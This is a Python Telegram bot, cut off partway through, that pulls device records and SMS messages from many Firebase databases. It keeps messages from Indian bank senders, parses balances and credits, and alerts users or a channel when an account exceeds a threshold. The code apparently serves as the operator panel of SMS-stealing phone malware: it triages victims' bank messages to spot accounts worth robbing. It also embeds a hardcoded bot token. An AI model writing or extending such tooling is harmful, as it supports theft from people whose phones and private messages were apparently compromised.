#!/usr/bin/env python3
# =====================================================================
# 💰 Firebase Balance Monitor Bot - by @papiatma
# Multi-user + Channel Forwarding + Railway Compatible
# =====================================================================

import os
import re
import json
import time
import asyncio
import logging
import aiohttp
from datetime import datetime
from pathlib import Path

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, ContextTypes, filters
)

# =====================================================================
# CONFIG - Credentials Set Directly
# =====================================================================
BOT_TOKEN = "9069119659:AAGo-yLM_Gcw_gltiiNefrX0_NT7JCh_06c"
ADMIN_IDS = [8922842091]
FORWARD_CHANNEL_ID = -1004380032004
ALLOW_ALL_USERS = True

# Concurrent request limits
MAX_CONCURRENT_REQUESTS = 10
REQUEST_TIMEOUT = 10
BATCH_SIZE = 20
BATCH_DELAY = 1  # seconds between batches

# Liveness check limits
LIVENESS_BATCH_SIZE = 50
LIVENESS_BATCH_DELAY = 2
LIVENESS_MAX_CONCURRENT = 20

BASE_DIR = Path(os.getcwd())
DATA_DIR = BASE_DIR / "data"
USERS_DIR = DATA_DIR / "users"

DATA_DIR.mkdir(parents=True, exist_ok=True)
USERS_DIR.mkdir(parents=True, exist_ok=True)

DEFAULT_MIN_BALANCE = 5000
DEFAULT_CREDIT_ALERT = 5000
CHECK_INTERVAL = 60

BLOCKED_BANK_LABELS = {
    "MITLAB", "BMBSECE", "TIPSON", "KFINTH", "UJJIVN", "GCLCOM", "SPICPE",
    "ACBLBK", "MESHO", "TDCBNK", "OGBTXN", "VKRNGE", "WFPMLD", "PATELW",
    "VSESSL", "RMLSMS", "MKFSLP", "GKNMHL", "DKCMUL", "NVKRSH", "PUSHPF",
    "LDCCBK", "SMWMLK", "MSBTRD", "NAVIAM", "BMSECE", "RSBPLT", "HLFMSG",
    "INVENT", "CRTSFE", "INDBTQ", "LCGPHY", "AXITEC", "HEMSEC", "SLCBNK",
    "AMAATR", "COPBKS", "KAGBNK", "TUCBNG", "SSFBNK", "INNOVS", "ARCHFN",
    "DEFSEC", "TMPSPR", "SBASKT", "RANKMF", "MSBPLB", "VAMSGL", "VERTEX",
    "LCGMLK", "TSLCOM", "PRUDNT", "DDBDDE", "ADSADS", "TNGBNK", "SRSABK",
    "UPGBX", "KDCBAK", "AIRBNK", "QWKCLR", "MNMSPL", "AMBITS", "ASHIKA",
    "ALSRAM", "VIJETA", "BELFIN", "BFLFIN", "VERSIS", "VERISS", "IVERIS",
    "MYDTUH", "KYATRD", "ANMSFT", "ANMOCA", "ROCASM", "JKONLN", "MCCOYY",
    "PRHKCG", "NAVIAT", "ANANTS", "CBPLLL", "ASBPL", "RUDRAS", "ISLLTD",
    "RWSECA", "RSBPLS", "TTIBIL", "SISPSG", "SOLIYM", "INZAXS", "MDMSBK",
    "IOBCHN", "BCBANK", "SDCCBA", "RDMTCS", "SKBANK", "TPPLAY", "QWFSTG",
    "IRSMSA", "RGBANK"
}

# Valid Indian bank sender ID patterns (whitelist) - COMPREHENSIVE
VALID_BANK_SENDER_PATTERNS = [
    # HDFC Bank - Multiple formats
    r'^HDFCBK', r'^HDFCBA', r'^HDFCAL', r'^HDFCBN', r'^HDFCCC',
    r'^HDFCDC', r'^HDFCFD', r'^HDFCGC', r'^HDFCHI', r'^HDFCHL',
    r'^HDFCIT', r'^HDFCLI', r'^HDFCPL', r'^HDFCRD', r'^HDFCSD',
    r'^HDFCSE', r'^HDFCUN', r'^HRHDFC', r'^DPCSDX', r'^EBTALT',
    
    # SBI Bank - Multiple formats
    r'^SBIBNK', r'^SBIBN', r'^SBIUPI', r'^SBIINB', r'^ATMSBI',
    r'^ATMSMS', r'^ATMTAD', r'^ATMMON', r'^ATMMVS', r'^ACEPLC',
    r'^AGMITS', r'^CBSSBI', r'^CCCDEL', r'^CCHRIR', r'^CCONLN',
    r'^CCPCAH', r'^CCPCCN', r'^CCRSBI', r'^CMPHYD', r'^CFOBAN',
    r'^CSDSBI', r'^CTDSBI', r'^CTMUGM', r'^DBPSBI', r'^DSADM',
    r'^EDSADM', r'^FIDSBI', r'^FMCLUC', r'^FSLOCT', r'^GCCSBI',
    r'^GRCSBG', r'^GRCSBI', r'^GSCLOC', r'^HRMSCC', r'^IAPPRV',
    r'^ICMTRG', r'^IMAHYD', r'^ISDSBI', r'^ITCOMP', r'^ITRISK',
    r'^ITRSNC', r'^ITSDEL', r'^ITSLHO', r'^MMSBI', r'^RBOPEN',
    r'^RMMBNR', r'^RMRBLY', r'^SBCDRE', r'^SBCWMS', r'^SBDBTL',
    r'^SBDCOG', r'^SBECOM', r'^SBEPAY', r'^SBEREG', r'^SBERMS',
    r'^SBFIAH', r'^SBFIMF', r'^SBGALR', r'^SBGITC', r'^DGTBNK',
    
    # ICICI Bank - Multiple formats
    r'^ICICIB', r'^ICICIN', r'^ICICBK', r'^ICIBNK', r'^ICBANK',
    r'^ICICIH', r'^ICICIK', r'^ICICIL', r'^ICICTC', r'^ICIEMP',
    r'^ICIOTP', r'^ISRVCE', r'^ISECLD',
    
    # Axis Bank - Multiple formats
    r'^AXISBK', r'^AXISB', r'^AXISHR', r'^AXISIN', r'^AXISMR',
    r'^AXISPR', r'^AXISSR', r'^AXSFI', r'^AXSFIN', r'^FCHRGE',
    r'^UTIBNK',
    
    # Kotak Mahindra Bank
    r'^KOTAKB', r'^KKBK',
    
    # Punjab National Bank
    r'^PNBKOT', r'^PNBKN', r'^PUNBNK',
    
    # Bank of Baroda - Multiple formats
    r'^BOBRBK', r'^BOBAR', r'^BOBBIZ', r'^BOBBNK', r'^BOBCMS',
    r'^BOBCRM', r'^BOBFRM', r'^BOBMSG', r'^BOBOTP', r'^BOBRAJ',
    r'^BOBSCE', r'^BOBSCF', r'^BOBSMS', r'^BOBTRE', r'^BOBTXN',
    r'^BOBUPG', r'^BOBUPI',
    
    # IDFC First Bank - Multiple formats
    r'^IDFCBK', r'^IDFIFB', r'^IDFCCM', r'^IDFCFB', r'^IDFCFZ',
    r'^IDFCIT', r'^IDFCTS', r'^IDFCZ', r'^IDFSIT',
    
    # IndusInd Bank
    r'^INDUSB', r'^INDUSA', r'^INDUSO',
    
    # Yes Bank
    r'^YESBNK', r'^YESBKN',
    
    # Federal Bank - Multiple formats
    r'^FEDBNK', r'^FBL', r'^FEDADV', r'^FEDOTP',
    
    # Canara Bank - Multiple formats
    r'^CANBNK', r'^CAANBK', r'^CANRRB', r'^CANRWD',
    
    # City Union Bank - Multiple formats
    r'^CUBANK', r'^CUBFST', r'^CUBLTD', r'^CUBOTP', r'^CUBSMS',
    r'^CUBUPI',
    
    # RBL Bank - Multiple formats
    r'^RATBNK', r'^RBLBK', r'^FASTDV',
    
    # AU Small Finance Bank (SEPARATE BANK)
    r'^AUBANK', r'^AUBMSG', r'^AUBSMS',
    
    # DCB Bank
    r'^DCBBNK', r'^DCBANK', r'^DCBDCB',
    
    # Karnataka Bank
    r'^KARBNK',
    
    # Karur Vysya Bank
    r'^KVBANK',
    
    # South Indian Bank
    r'^SIBANK', r'^SIB',
    
    # Tamilnad Mercantile Bank
    r'^TMBANK',
    
    # Jammu & Kashmir Bank
    r'^JKBANK', r'^JKCARD',
    
    # Dhanlaxmi Bank
    r'^DHANBK',
    
    # CSB Bank
    r'^CSBBNK',
    
    # Citibank
    r'^CITIBK', r'^CITIBA', r'^CITIBN', r'^CITI',
    
    # HSBC Bank
    r'^HSBCBK', r'^HSBCEX', r'^HSBCIM', r'^HSBCIN',
    
    # Standard Chartered Bank
    r'^STANBK', r'^FROMSC',
    
    # DBS Bank
    r'^DBSBNK',
    
    # Deutsche Bank
    r'^DEUTBK', r'^DBALRT',
    
    # IDBI Bank
    r'^IDBIBK', r'^IDBIDL',
    
    # Indian Bank
    r'^INDBNK', r'^INBUPI',
    
    # Indian Overseas Bank - Multiple formats
    r'^IOBBNK', r'^IOBANK', r'^IOBATM', r'^IOBBQR', r'^IOBCHN',
    r'^IOBHRD', r'^IOBJLS', r'^IOBMKT', r'^IOBOTP',
    
    # Bank of India - Multiple formats
    r'^BOIIND', r'^BOIINT', r'^BOIJGB', r'^BOILON', r'^BOINJG',
    r'^BOIREM', r'^BOISAF', r'^BOISME', r'^BOIVKG', r'^BOIBAL',
    
    # Central Bank of India
    r'^CENTBK',
    
    # Union Bank of India
    r'^UNIONB', r'^UBIBNK',
    
    # Bank of Maharashtra
    r'^BOMBNK',
    
    # Andhra Bank
    r'^ANDBNK',
    
    # Corporation Bank
    r'^CORPBK',
    
    # Syndicate Bank - Multiple formats
    r'^SYNBNK', r'^ASBALT', r'^BRDSEC', r'^BPMCTR', r'^CIRALT',
    r'^COVIGL', r'^DGMGZB', r'^DGMGZD', r'^DGMRBD', r'^DMSALT',
    r'^EMLOTP', r'^FGMCHN', r'^FGMMUM', r'^GMCCDC', r'^GMPERS',
    r'^GMSMAD', r'^HOCPPC', r'^HOHRMS', r'^HOSRDD', r'^RIMUMB',
    r'^ROLUDH', r'^RONELL', r'^ROTVPM', r'^ROUDPI', r'^ROVARN',
    r'^RORURL',
    
    # Oriental Bank of Commerce
    r'^OBCBNK',
    
    # Vijaya Bank
    r'^VIJBNK',
    
    # Dena Bank
    r'^DENABK', r'^BKDENA',
    
    # Allahabad Bank
    r'^ALBANK',
    
    # Paytm Payments Bank (SEPARATE BANK)
    r'^PAYTM', r'^PAYTMP',
    
    # Airtel Payments Bank (SEPARATE BANK)
    r'^AIRTEL', r'^AIRBNK', r'^AIRBSE', r'^AIRBSI',
    
    # Fino Payments Bank (SEPARATE BANK)
    r'^FINOBK', r'^FINOHR', r'^FINOIN', r'^FINOPB', r'^FINO', r'^FSLBK',
    
    # Jio Payments Bank (SEPARATE BANK)
    r'^JPYBL',
    
    # NSDL Payments Bank (SEPARATE BANK)
    r'^NSDL',
    
    # India Post Payments Bank (SEPARATE BANK)
    r'^IPBCOM', r'^IPBKYC', r'^IPBMSG', r'^IPBOFR', r'^IPBOTP', r'^IPBSEC',
    
    # Equitas Small Finance Bank (SEPARATE BANK)
    r'^EQUITAS', r'^EQBANK', r'^EQUTAS', r'^EQUTAT', r'^EQUTAX',
    
    # Jana Small Finance Bank (SEPARATE BANK)
    r'^JANABK', r'^JANATR', r'^JANATX',
    
    # Fincare Small Finance Bank (SEPARATE BANK)
    r'^FNCARE',
    
    # Suryoday Small Finance Bank (SEPARATE BANK)
    r'^SURYODAY',
    
    # Ujjivan Small Finance Bank (SEPARATE BANK)
    r'^UJJIVAN',
    
    # Bandhan Bank (SEPARATE BANK)
    r'^BANDHAN', r'^BDNSMS', r'^BNDNBK', r'^BNDNHL',
    
    # ESAF Small Finance Bank (SEPARATE BANK)
    r'^ESAFIT', r'^ESAFOT', r'^ESAFPB', r'^ESAFPR', r'^ESAFSF',
    r'^ESAFTR', r'^ESFUAT', r'^EASFBT',
    
    # Fincare Small Finance Bank (SEPARATE BANK)
    r'^107750',
]

# Spam sender patterns to block
SPAM_SENDER_PATTERNS = [
    r'^[A-Z]{6}\d',  # 6 letters followed by numbers (junk)
    r'^[A-Z]{2}\d{4}',  # 2 letters + 4 numbers
    r'^\d{6}',  # All numbers
    r'^VM-',  # VM- prefix (junk)
    r'^JD-',  # JD- prefix (junk)
    r'^BZ-',  # BZ- prefix (junk)
    r'^AD-',  # AD- prefix (junk)
    r'^[A-Z]{2}-[A-Z]{4}',  # XX-XXXX pattern (junk)
    # Add specific spam senders
    r'^PUREBR',  # Pure spam
    r'^SPAMBR',  # Spam broker
    r'^LOANBR',  # Loan broker
    r'^OFFERBR', # Offer broker
    r'^MARKET',  # Marketing
    r'^PROMO',   # Promotional
    r'^ADVER',   # Advertisement
]

# Logging
logging.basicConfig(
    format='%(asctime)s - %(levelname)s - %(message)s',
    level=logging.INFO,
    handlers=[logging.StreamHandler()]
)
logger = logging.getLogger(__name__)

# =====================================================================
# DATABASE - Per User Isolation
# =====================================================================

def get_user_dir(user_id):
    user_dir = USERS_DIR / str(user_id)
    user_dir.mkdir(parents=True, exist_ok=True)
    return user_dir

def load_user_json(user_id, filename, default=None):
    if default is None:
        default = {}
    file_path = get_user_dir(user_id) / filename
    try:
        with open(file_path, 'r') as f:
            return json.load(f)
    except:
        return default

def save_user_json(user_id, filename, data):
    file_path = get_user_dir(user_id) / filename
    with open(file_path, 'w') as f:
        json.dump(data, f, indent=2)

def get_user_settings(user_id):
    return load_user_json(user_id, "settings.json", {
        "min_balance": DEFAULT_MIN_BALANCE,
        "credit_alert": DEFAULT_CREDIT_ALERT,
        "bank_filter": [],
        "device_filter": "online",
        "auto_refresh": True,
        "credit_notify_enabled": False,
        "credit_notify_channel_id": ""
    })

def save_user_settings(user_id, settings):
    save_user_json(user_id, "settings.json", settings)

def get_user_firebases(user_id):
    return load_user_json(user_id, "firebases.json", {})

def save_user_firebases(user_id, firebases):
    save_user_json(user_id, "firebases.json", firebases)

def get_user_credits(user_id):
    return load_user_json(user_id, "credits.json", {})

def save_user_credits(user_id, credits):
    save_user_json(user_id, "credits.json", credits)

USERS_REGISTRY = DATA_DIR / "users_registry.json"

def register_user(user_id, username, first_name):
    registry = load_json(USERS_REGISTRY, {})
    if str(user_id) not in registry:
        registry[str(user_id)] = {
            "username": username,
            "first_name": first_name,
            "registered_at": datetime.now().isoformat(),
            "last_active": datetime.now().isoformat()
        }
        save_json(USERS_REGISTRY, registry)
    else:
        registry[str(user_id)]["last_active"] = datetime.now().isoformat()
        save_json(USERS_REGISTRY, registry)

def load_json(file_path, default=None):
    if default is None:
        default = {}
    try:
        with open(file_path, 'r') as f:
            return json.load(f)
    except:
        return default

def save_json(file_path, data):
    with open(file_path, 'w') as f:
        json.dump(data, f, indent=2)

def is_admin(user_id):
    return user_id in ADMIN_IDS

def can_use_bot(user_id):
    if is_admin(user_id):
        return True
    return ALLOW_ALL_USERS

# =====================================================================
# FIREBASE FUNCTIONS
# =====================================================================

def extract_firebase_url(text):
    patterns = [
        # Region-specific firebasedatabase.app URLs
        r'https://[a-zA-Z0-9-]+-default-rtdb\.[a-z-]+\.firebasedatabase\.app',
        # Standard firebasedatabase.app
        r'https://[a-zA-Z0-9-]+\.firebasedatabase\.app',
        # Standard firebaseio.com with default-rtdb
        r'https://[a-zA-Z0-9-]+-default-rtdb\.firebaseio\.com',
        # Standard firebaseio.com
        r'https://[a-zA-Z0-9-]+\.firebaseio\.com',
        # Without https://
        r'[a-zA-Z0-9-]+-default-rtdb\.[a-z-]+\.firebasedatabase\.app',
        r'[a-zA-Z0-9-]+\.firebasedatabase\.app',
        r'[a-zA-Z0-9-]+-default-rtdb\.firebaseio\.com',
        r'[a-zA-Z0-9-]+\.firebaseio\.com'
    ]
    for pattern in patterns:
        match = re.search(pattern, text)
        if match:
            url = match.group(0)
            if not url.startswith('http'):
                url = 'https://' + url
            return url
    return None

def extract_firebase_key(text):
    patterns = [
        r'["\']?([A-Za-z0-9_-]{40,})["\']?',
        r'key["\']?\s*[:=]\s*["\']?([A-Za-z0-9_-]+)["\']?',
        r'secret["\']?\s*[:=]\s*["\']?([A-Za-z0-9_-]+)["\']?',
        r'auth["\']?\s*[:=]\s*["\']?([A-Za-z0-9_-]+)["\']?'
    ]
    for pattern in patterns:
        match = re.search(pattern, text)
        if match:
            key = match.group(1)
            if len(key) >= 20:
                return key
    return None

def parse_firebase_txt(file_content):
    firebases = []
    lines = file_content.split('\n')
    for i, line in enumerate(lines):
        url = extract_firebase_url(line)
        if url:
            key = extract_firebase_key(line)
            if not key:
                for j in range(i+1, min(i+4, len(lines))):
                    key = extract_firebase_key(lines[j])
                    if key:
                        break
            firebases.append({
                "url": url,
                "key": key or "",
                "added_at": datetime.now().isoformat()
            })
    return firebases

def is_blocked_bank(bank_name):
    compact = re.sub(r'[^A-Z0-9]', '', bank_name.upper())
    if compact in BLOCKED_BANK_LABELS:
        return True
    for code in BLOCKED_BANK_LABELS:
        if code in compact:
            return True
    return False

def is_valid_bank_sender(sender):
    """Check if sender is a valid Indian bank sender ID"""
    sender_upper = sender.strip().upper()
    
    # Check against spam patterns first
    for pattern in SPAM_SENDER_PATTERNS:
        if re.match(pattern, sender_upper):
            return False
    
    # Check against valid bank patterns
    for pattern in VALID_BANK_SENDER_PATTERNS:
        if re.match(pattern, sender_upper):
            return True
    
    # If no match, check if it looks like a bank sender (6 chars, alphanumeric)
    if len(sender_upper) == 6 and sender_upper.isalnum():
        # Additional check: should not be in blocked list
        if not is_blocked_bank(sender_upper):
            return True
    
    return False

def clean_bank_name(sender):
    """Extract clean bank name from sender ID"""
    sender_upper = sender.strip().upper()
    
    # Map sender IDs to bank names (COMPREHENSIVE)
    bank_mapping = {
        # HDFC Bank
        'HDFCBK': 'HDFC Bank',
        'HDFCBA': 'HDFC Bank',
        'HDFCAL': 'HDFC Bank',
        'HDFCBN': 'HDFC Bank',
        'HDFCCC': 'HDFC Bank',
        'HDFCDC': 'HDFC Bank',
        'HDFCFD': 'HDFC Bank',
        'HDFCGC': 'HDFC Bank',
        'HDFCHI': 'HDFC Bank',
        'HDFCHL': 'HDFC Bank',
        'HDFCIT': 'HDFC Bank',
        'HDFCLI': 'HDFC Bank',
        'HDFCPL': 'HDFC Bank',
        'HDFCRD': 'HDFC Bank',
        'HDFCSD': 'HDFC Bank',
        'HDFCSE': 'HDFC Bank',
        'HDFCUN': 'HDFC Bank',
        'HRHDFC': 'HDFC Bank',
        
        # SBI Bank
        'SBIBNK': 'SBI Bank',
        'SBIBN': 'SBI Bank',
        'SBIUPI': 'SBI Bank',
        'SBIINB': 'SBI Bank',
        'ATMSBI': 'SBI Bank',
        'ATMSMS': 'SBI Bank',
        
        # ICICI Bank
        'ICICIB': 'ICICI Bank',
        'ICICIN': 'ICICI Bank',
        'ICICBK': 'ICICI Bank',
        'ICIBNK': 'ICICI Bank',
        'ICBANK': 'ICICI Bank',
        'ICICIH': 'ICICI Bank',
        'ICICIK': 'ICICI Bank',
        'ICICIL': 'ICICI Bank',
        'ICICTC': 'ICICI Bank',
        'ICIOTP': 'ICICI Bank',
        
        # Axis Bank
        'AXISBK': 'Axis Bank',
        'AXISB': 'Axis Bank',
        'AXISHR': 'Axis Bank',
        'AXISIN': 'Axis Bank',
        'AXISMR': 'Axis Bank',
        'AXISPR': 'Axis Bank',
        'AXISSR': 'Axis Bank',
        'UTIBNK': 'Axis Bank',
        
        # Kotak Mahindra Bank
        'KOTAKB': 'Kotak Mahindra Bank',
        'KKBK': 'Kotak Mahindra Bank',
        
        # Punjab National Bank
        'PNBKOT': 'Punjab National Bank',
        'PNBKN': 'Punjab National Bank',
        'PUNBNK': 'Punjab National Bank',
        
        # Bank of Baroda
        'BOBRBK': 'Bank of Baroda',
        'BOBAR': 'Bank of Baroda',
        'BOBBIZ': 'Bank of Baroda',
        'BOBBNK': 'Bank of Baroda',
        'BOBCMS': 'Bank of Baroda',
        'BOBMSG': 'Bank of Baroda',
        'BOBSMS': 'Bank of Baroda',
        'BOBUPI': 'Bank of Baroda',
        
        # IDFC First Bank
        'IDFCBK': 'IDFC First Bank',
        'IDFIFB': 'IDFC First Bank',
        'IDFCCM': 'IDFC First Bank',
        'IDFCFB': 'IDFC First Bank',
        'IDFCFZ': 'IDFC First Bank',
        
        # IndusInd Bank
        'INDUSB': 'IndusInd Bank',
        'INDUSA': 'IndusInd Bank',
        'INDUSO': 'IndusInd Bank',
        
        # Yes Bank
        'YESBNK': 'Yes Bank',
        
        # Federal Bank
        'FEDBNK': 'Federal Bank',
        'FBL': 'Federal Bank',
        'FEDADV': 'Federal Bank',
        
        # Canara Bank
        'CANBNK': 'Canara Bank',
        'CAANBK': 'Canara Bank',
        'CANRRB': 'Canara Bank',
        
        # City Union Bank
        'CUBANK': 'City Union Bank',
        'CUBFST': 'City Union Bank',
        'CUBLTD': 'City Union Bank',
        
        # RBL Bank
        'RATBNK': 'RBL Bank',
        'RBLBK': 'RBL Bank',
        
        # AU Small Finance Bank
        'AUBANK': 'AU Small Finance Bank',
        'AUBMSG': 'AU Small Finance Bank',
        'AUBSMS': 'AU Small Finance Bank',
        
        # DCB Bank
        'DCBBNK': 'DCB Bank',
        'DCBANK': 'DCB Bank',
        
        # Karnataka Bank
        'KARBNK': 'Karnataka Bank',
        
        # Jammu & Kashmir Bank
        'JKBANK': 'J&K Bank',
        
        # Dhanlaxmi Bank
        'DHANBK': 'Dhanlaxmi Bank',
        
        # CSB Bank
        'CSBBNK': 'CSB Bank',
        
        # Citibank
        'CITIBK': 'Citibank',
        'CITIBA': 'Citibank',
        'CITIBN': 'Citibank',
        'CITI': 'Citibank',
        
        # HSBC Bank
        'HSBCBK': 'HSBC Bank',
        'HSBCEX': 'HSBC Bank',
        'HSBCIM': 'HSBC Bank',
        'HSBCIN': 'HSBC Bank',
        
        # Standard Chartered Bank
        'STANBK': 'Standard Chartered Bank',
        
        # DBS Bank
        'DBSBNK': 'DBS Bank',
        
        # Deutsche Bank
        'DEUTBK': 'Deutsche Bank',
        
        # IDBI Bank
        'IDBIBK': 'IDBI Bank',
        'IDBIDL': 'IDBI Bank',
        
        # Indian Bank
        'INDBNK': 'Indian Bank',
        'INBUPI': 'Indian Bank',
        
        # Indian Overseas Bank
        'IOBBNK': 'Indian Overseas Bank',
        'IOBANK': 'Indian Overseas Bank',
        'IOBATM': 'Indian Overseas Bank',
        
        # Bank of India
        'BOIIND': 'Bank of India',
        'BOIINT': 'Bank of India',
        'BOIJGB': 'Bank of India',
        'BOIBAL': 'Bank of India',
        
        # Central Bank of India
        'CENTBK': 'Central Bank of India',
        
        # Union Bank of India
        'UNIONB': 'Union Bank of India',
        'UBIBNK': 'Union Bank of India',
        
        # Bank of Maharashtra
        'BOMBNK': 'Bank of Maharashtra',
        
        # Andhra Bank
        'ANDBNK': 'Andhra Bank',
        
        # Corporation Bank
        'CORPBK': 'Corporation Bank',
        
        # Syndicate Bank
        'SYNBNK': 'Syndicate Bank',
        
        # Oriental Bank of Commerce
        'OBCBNK': 'Oriental Bank of Commerce',
        
        # Vijaya Bank
        'VIJBNK': 'Vijaya Bank',
        
        # Dena Bank
        'DENABK': 'Dena Bank',
        'BKDENA': 'Dena Bank',
        
        # Allahabad Bank
        'ALBANK': 'Allahabad Bank',
        
        # Paytm Payments Bank (SEPARATE)
        'PAYTM': 'Paytm Payments Bank',
        'PAYTMP': 'Paytm Payments Bank',
        
        # Airtel Payments Bank (SEPARATE)
        'AIRTEL': 'Airtel Payments Bank',
        'AIRBNK': 'Airtel Payments Bank',
        'AIRBSE': 'Airtel Payments Bank',
        'AIRBSI': 'Airtel Payments Bank',
        
        # Fino Payments Bank (SEPARATE)
        'FINOBK': 'Fino Payments Bank',
        'FINOHR': 'Fino Payments Bank',
        'FINOIN': 'Fino Payments Bank',
        'FINOPB': 'Fino Payments Bank',
        'FINO': 'Fino Payments Bank',
        'FSLBK': 'Fino Payments Bank',
        
        # Jio Payments Bank (SEPARATE)
        'JPYBL': 'Jio Payments Bank',
        
        # NSDL Payments Bank (SEPARATE)
        'NSDL': 'NSDL Payments Bank',
        
        # India Post Payments Bank (SEPARATE)
        'IPBCOM': 'India Post Payments Bank',
        'IPBKYC': 'India Post Payments Bank',
        'IPBMSG': 'India Post Payments Bank',
        'IPBOFR': 'India Post Payments Bank',
        'IPBOTP': 'India Post Payments Bank',
        'IPBSEC': 'India Post Payments Bank',
        
        # Equitas Small Finance Bank (SEPARATE)
        'EQUITAS': 'Equitas Small Finance Bank',
        'EQBANK': 'Equitas Small Finance Bank',
        'EQUTAS': 'Equitas Small Finance Bank',
        'EQUTAT': 'Equitas Small Finance Bank',
        'EQUTAX': 'Equitas Small Finance Bank',
        
        # Jana Small Finance Bank (SEPARATE)
        'JANABK': 'Jana Small Finance Bank',
        'JANATR': 'Jana Small Finance Bank',
        'JANATX': 'Jana Small Finance Bank',
        
        # Fincare Small Finance Bank (SEPARATE)
        'FNCARE': 'Fincare Small Finance Bank',
        
        # Suryoday Small Finance Bank (SEPARATE)
        'SURYODAY': 'Suryoday Small Finance Bank',
        
        # Ujjivan Small Finance Bank (SEPARATE)
        'UJJIVAN': 'Ujjivan Small Finance Bank',
        
        # Bandhan Bank (SEPARATE)
        'BANDHAN': 'Bandhan Bank',
        'BDNSMS': 'Bandhan Bank',
        'BNDNBK': 'Bandhan Bank',
        'BNDNHL': 'Bandhan Bank',
        
        # ESAF Small Finance Bank (SEPARATE)
        'ESAFIT': 'ESAF Small Finance Bank',
        'ESAFOT': 'ESAF Small Finance Bank',
        'ESAFPB': 'ESAF Small Finance Bank',
        'ESAFPR': 'ESAF Small Finance Bank',
        'ESAFSF': 'ESAF Small Finance Bank',
        'ESAFTR': 'ESAF Small Finance Bank',
        'ESFUAT': 'ESAF Small Finance Bank',
        'EASFBT': 'ESAF Small Finance Bank',
    }
    
    # Check exact match first
    for sender_id, bank_name in bank_mapping.items():
        if sender_upper.startswith(sender_id):
            return bank_name
    
    # If no match, return sender as-is
    return sender

async def get_firebase_data(url, key, path="clients"):
    try:
        params = {"auth": key} if key else {}
        full_url = f"{url}/{path}.json"
        
        async with aiohttp.ClientSession() as session:
            async with session.get(
                full_url,
                params=params,
                timeout=aiohttp.ClientTimeout(total=REQUEST_TIMEOUT)
            ) as response:
                if response.status == 200:
                    return await response.json()
                return None
    except asyncio.TimeoutError:
        logger.error(f"Firebase timeout: {url}")
        return None
    except Exception as e:
        logger.error(f"Firebase fetch error: {e}")
        return None

async def check_firebase_alive(url, key=""):
    """Check if Firebase URL is alive and responding"""
    try:
        params = {"auth": key} if key else {}
        full_url = f"{url}/.json"
        
        async with aiohttp.ClientSession() as session:
            async with session.get(
                full_url,
                params=params,
                timeout=aiohttp.ClientTimeout(total=5)
            ) as response:
                # If we get any HTTP response (even 401/403), Firebase is alive
                # Only dead if connection fails or 404
                return response.status in [200, 401, 403]
    except:
        return False

async def get_all_devices(firebase_url, firebase_key):
    data = await get_firebase_data(firebase_url, firebase_key, "clients")
    if not data:
        return []
    devices = []
    for device_id, device_data in data.items():
        if not isinstance(device_data, dict):
            continue
        model = device_data.get("modelName") or device_data.get("model") or device_id
        phone = device_data.get("mobNo") or device_data.get("phoneNumber") or ""
        provider = device_data.get("service_provider") or ""
        is_online = device_data.get("status") == True
        battery = device_data.get("battery") or "—"
        devices.append({
            "device_id": device_id,
            "firebase_url": firebase_url,
            "model": model,
            "phone": phone,
            "battery": battery,
            "provider": provider,
            "is_online": is_online
        })
    return devices

async def get_device_messages(firebase_url, firebase_key, device_id):
    data = await get_firebase_data(firebase_url, firebase_key, f"messages/{device_id}")
    if not data or not isinstance(data, dict):
        return []
    messages = []
    for msg_id, msg_data in data.items():
        if not isinstance(msg_data, dict):
            continue
        text = msg_data.get("message") or msg_data.get("body") or msg_data.get("text") or ""
        sender = msg_data.get("sender") or msg_data.get("from") or "Unknown"
        timestamp = msg_data.get("dateTime") or msg_data.get("time") or ""
        if text:
            messages.append({
                "text": text,
                "sender": sender,
                "time": timestamp
            })
    return messages[-150:]

def parse_balance_from_sms(sms_text, sender):
    """
    Parse balance and transaction info from SMS.
    Supports all major Indian bank formats.
    Filters out spam senders.
    """
    if not sms_text:
        return None
    
    # Check if sender is valid bank
    if not is_valid_bank_sender(sender):
        return None
    
    sms_lower = sms_text.lower()
    
    # Get clean bank name
    bank_name = clean_bank_name(sender)
    
    # Extract balance - multiple patterns for different banks
    balance = None
    balance_patterns = [
        r'(?:bal(?:ance)?|avail(?:able)?|avlbl|avl)\s*(?:is|:|=)?\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'(?:rs\.?|inr|₹)\s*([\d,]+\.?\d*)\s*(?:bal(?:ance)?|avail(?:able)?)',
        r'\b(?:bal|balance)\b.*?(?:rs\.?|inr|₹)\s*([\d,]+\.?\d*)',
        r'available\s+bal(?:ance)?\s*:\s*(?:inr|rs\.?|₹)\s*([\d,]+\.?\d*)',
        r'avail\s+bal\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'balance\s+as\s+on.*?(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'a/c\s+bal(?:ance)?\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'balance[:\s]+([\d,]+\.?\d*)'
    ]
    
    for pattern in balance_patterns:
        match = re.search(pattern, sms_text, re.IGNORECASE)
        if match:
            balance = match.group(1).replace(',', '')
            break
    
    # Extract transaction amount with context awareness
    transaction_amount = None
    transaction_type = None
    
    # Credit patterns (money coming IN to YOUR account)
    credit_patterns = [
        r'credit(?:ed)?\s*(?:to\s+your\s+account)?\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'(?:rs\.?|inr|₹)\s*([\d,]+\.?\d*)\s*credit(?:ed)?\s*(?:to\s+your\s+account)?',
        r'received\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)\s*(?:in\s+your\s+account)?',
        r'deposit(?:ed)?\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'(?:rs\.?|inr|₹)\s*([\d,]+\.?\d*)\s*(?:credited|received|deposited)'
    ]
    
    # Debit patterns (money going OUT from YOUR account)
    debit_patterns = [
        r'debit(?:ed)?\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'(?:rs\.?|inr|₹)\s*([\d,]+\.?\d*)\s*debit(?:ed)?',
        r'withdraw(?:n)?\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'paid\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'spent\s*(?:rs\.?|inr|₹)?\s*([\d,]+\.?\d*)',
        r'(?:rs\.?|inr|₹)\s*([\d,]+\.?\d*)\s*(?:debited|withdrawn|paid|spent)',
        # Special: "debited from your account"
